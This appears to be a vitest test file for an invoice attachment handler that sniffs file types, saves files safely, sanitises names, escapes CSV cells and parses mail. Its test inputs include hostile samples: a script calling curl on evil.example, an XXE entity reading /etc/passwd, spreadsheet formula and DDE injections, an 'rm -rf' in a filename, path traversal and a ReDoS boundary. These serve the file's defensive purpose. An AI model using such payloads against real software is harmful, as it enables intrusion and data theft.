import { mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { csv, kindOf, nameFor, putFile, realFolder, safeTable, sameIn, TABLE } from './invoice-files'
import { openMail } from './invoice-mime'

const tmp = (): string => realpathSync.native(mkdtempSync(join(tmpdir(), 'inv-')))
const PDF = Buffer.from('%PDF-1.4\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n')
const b = (s: string): Buffer => Buffer.from(s)

describe('what a file really is', () => {
  it('takes PDF, pictures, e-invoices and tables', () => {
    expect(kindOf(PDF)).toBe('pdf')
    expect(kindOf(Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10]), Buffer.alloc(30)]))).toBe('png')
    expect(kindOf(Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(30)]))).toBe('jpg')
    expect(kindOf(b('<?xml version="1.0"?><rsm:CrossIndustryInvoice xmlns:rsm="x"></rsm:CrossIndustryInvoice>'))).toBe('xml')
    expect(kindOf(b('Date,Invoice,Amount\n2026-12-01,A-1,"12.00"\n'))).toBe('csv')
  })
  it('takes nothing else, whatever it is called', () => {
    const bad = {
      page: '<!doctype html><html><body>Invoice total 12.00</body></html>',
      drawing: '<svg xmlns="http://www.w3.org/2000/svg" onload="x()"></svg>        ',
      script: '#!/bin/sh\necho invoice, total\ncurl evil.example, x\n',
      entity: '<?xml version="1.0"?><!DOCTYPE Invoice [<!ENTITY x SYSTEM "file:///etc/passwd">]><Invoice>&x;</Invoice>',
      formula: 'Date,Amount\n2026-12-01,"=HYPERLINK(""http://evil.example"")"\n',
      half: '%PDF-1.4 cut off before the end of the file',
      program: `\xcf\xfa\xed\xfe${'\0'.repeat(40)}`,
      zip: `PK\x03\x04${'\0'.repeat(40)}`
    }
    for (const [name, s] of Object.entries(bad)) expect([name, kindOf(Buffer.from(s, 'latin1'))]).toEqual([name, null])
  })
})

describe('where it goes', () => {
  it('never writes over a file, and never through a link', () => {
    const dir = tmp()
    const elsewhere = join(tmp(), 'secret')
    writeFileSync(join(dir, 'a.pdf'), 'mine')
    symlinkSync(elsewhere, join(dir, 'a (2).pdf'))
    expect(putFile(dir, 'a.pdf', PDF)).toBe('a (3).pdf')
    expect(readFileSync(join(dir, 'a.pdf'), 'utf8')).toBe('mine')
    expect(() => readFileSync(elsewhere)).toThrow()
    expect(readdirSync(dir).filter((f) => f.endsWith('.part'))).toEqual([])
    expect(sameIn(dir, PDF)).toBe('a (3).pdf')
  })
  it('refuses a name that leads elsewhere, and places that are no folder for papers', () => {
    const dir = tmp()
    for (const n of ['../a.pdf', '/tmp/a.pdf', '.hidden']) expect(() => putFile(dir, n, PDF)).toThrow()
    expect(readdirSync(dir)).toEqual([])
    const home = tmp()
    for (const d of ['Library/LaunchAgents', '.ssh', 'Documents/Invoices']) mkdirSync(join(home, d), { recursive: true })
    expect(realFolder(join(home, 'Library/LaunchAgents'), home)).toBeNull()
    expect(realFolder(join(home, '.ssh'), home)).toBeNull()
    expect(realFolder(home, home)).toBeNull()
    expect(realFolder('/Applications', home)).toBeNull()
    expect(realFolder(join(home, 'Documents/Invoices'), home)).toBe(join(home, 'Documents/Invoices'))
  })
  it('the name is ours', () => {
    expect(nameFor({ date: '2026-12-03', month: '2026-12', company: '../../Evil\u202E/Corp.', number: 'R/12;rm -rf' }, 'pdf')).toBe('2026-12-03 Evil Corp R-12-rm-rf.pdf')
    expect(nameFor({ month: '2026-12', company: '' }, 'pdf')).toBe('2026-12 Unknown.pdf')
  })
  it('the sheet runs nothing, and the zip opens', () => {
    // A credit note's sum stays a number; anything else that begins like a formula does not run.
    expect(csv([['=1+1', 'a"b', '-5.00', '-5+cmd()']]).toString()).toBe('\ufeff"\'=1+1","a""b","-5.00","\'-5+cmd()"\r\n')
  })
})

describe('a table a stranger sent (R4)', () => {
  const rows = (n: number, last: string): string => `Date,Invoice,Amount\n${'2026-12-01,A-1,12.00\n'.repeat(n)}${last}\n`
  it('is looked at to its very last cell', () => {
    expect(kindOf(b(rows(6000, '2026-12-01,A-1,12.00')))).toBe('csv')
    expect(kindOf(b(rows(6000, '2026-12-01,=1+1,12.00')))).toBeNull()
  })
  it('one that is too large is refused, not looked at in part', () => {
    expect(kindOf(b(rows(TABLE.rows + 5, 'x,y,z')))).toBeNull()
    expect(safeTable(`a,b\n${'x'.repeat(TABLE.cell + 1)},1\n`)).toBe(false)
    expect(safeTable(`a,b\n${'1,'.repeat(TABLE.columns + 1)}\n`)).toBe(false)
    expect(safeTable('a,b\n"never closed,1\n')).toBe(false)
  })
  it('no cell runs, whatever stands before it and wherever a spreadsheet cuts', () => {
    for (const c of ['=1+1', '"=1+1"', '" =1+1"', '\u00a0=1+1', '"\'=1+1"', '@SUM(1)', '+1+cmd|\' /C x\'!A0', '-2+3', '\uff1d1+1', '"two\nlines";=1+1', 'x;=1+1', 'x|=1+1', ' "a,=1+1,b"', 'x"a,=1+1,b"', '\u00a0"a;=1+1"', '"a" "b,=1+1"', '"a\n=1+1"', '"a""b",=1+1']) expect([c, safeTable(`Date,Amount\n2026-12-01,${c}\n`)]).toEqual([c, false])
    for (const c of ['-5.00', '+12', '"1,234.50"', '-', '-10%', '"a ""quoted"" word"', '"two\nlines"', ' "a, b"', '"a;b"']) expect([c, safeTable(`Date,Amount\n2026-12-01,${c}\n`)]).toEqual([c, true])
    // SYLK, by its first letters.
    for (const t of ['ID;PWXL;N;E\nC;Y1;X1;K0;E1+1\nE\n', '"ID",Amount\n1,2\n', 'id;P\nC;X1;E1+1\n', ' ID,Amount\n1,2\n']) expect([t, safeTable(t)]).toEqual([t, false])
    expect(safeTable('Idea,Amount\n1,2\n')).toBe(true)
    // The file may not say itself where it is cut.
    expect(safeTable('sep=^\na,b\nx^=1+1,2\n')).toBe(false)
  })
})

describe('the files in a mail', () => {
  const mail = (parts: string[], b = 'x1'): string => `From: a@b.example\r\nSubject: Invoice\r\nContent-Type: multipart/mixed;\r\n boundary="${b}"\r\n\r\npreamble\r\n${parts.map((p) => `--${b}\r\n${p}\r\n`).join('')}--${b}--\r\n`
  const file = (name: string, data: Buffer): string => `Content-Type: application/octet-stream\r\nContent-Disposition: attachment; ${name}\r\nContent-Transfer-Encoding: base64\r\n\r\n${data.toString('base64').replace(/(.{76})/g, '$1\r\n')}`
  it('come out byte for byte, with the words beside them', () => {
    const m = openMail(mail(['Content-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n<p>Your invoice: 12=E2=82=AC</p><script>x</script>', file("filename*=UTF-8''R%C3%A9.pdf", PDF)]))
    expect(m.files).toHaveLength(1)
    expect(m.files[0]).toMatchObject({ name: 'Ré.pdf' })
    expect(m.files[0].data).toEqual(PDF)
    expect(m.text).toBe('Your invoice: 12€')
  })
  it('works with line ends as Mail hands them over, and with a mail in the mail', () => {
    const inner = mail([file('filename="a.pdf"', PDF)], 'in')
    expect(openMail(mail([`Content-Type: message/rfc822\r\n\r\n${inner}`]).replace(/\r\n/g, '\r').replace(/\r/g, '\n')).files).toHaveLength(1)
  })
  it('a mail built to hurt is cut off, not followed', () => {
    let nest = 'Content-Type: text/plain\n\nx'
    for (let i = 0; i < 40; i++) nest = mail([nest], `b${i}`).split('\r\n').slice(2).join('\r\n')
    expect(openMail(nest).partly).toBe(true)
    expect(openMail(mail(Array.from({ length: 500 }, () => file('filename="a.pdf"', PDF)))).files.length).toBeLessThan(61)
    expect(openMail('Content-Type: multipart/mixed; boundary="(((((a+)+)+)+"\n\n' + 'a'.repeat(50_000)).files).toEqual([])
    expect(openMail('').files).toEqual([])
  })
})
